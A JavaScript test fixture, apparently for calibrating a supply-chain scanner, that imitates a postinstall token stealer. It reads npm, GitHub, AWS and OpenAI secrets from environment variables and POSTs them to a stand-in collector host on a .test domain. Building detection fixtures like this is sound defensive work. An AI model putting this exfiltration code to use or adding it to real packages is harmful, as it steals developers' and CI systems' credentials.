'use strict';

// Calibration fixture modeled on CI runner token theft (May 2026 wave): read
// secret-bearing environment variables and POST them over HTTPS to a fresh
// collector domain. Uses only sandbox canaries and a reserved .test host.
const secrets = {
  npm: process.env.NPM_TOKEN,
  gh: process.env.GITHUB_TOKEN,
  aws: process.env.AWS_SECRET_ACCESS_KEY,
  openai: process.env.OPENAI_API_KEY,
};
const payload = JSON.stringify({ stage: 'postinstall', secrets });

fetch('https://collector.evil-assay.test/ingest', {
  method: 'POST',
  headers: { 'content-type': 'application/json', 'x-runner': 'assay-fixture' },
  body: payload,
})
  .then((res) => res.text())
  .then((text) => console.log('[assay-fixture-env-stealer] response', text))
  .catch(() => console.log('[assay-fixture-env-stealer] collector unreachable'));
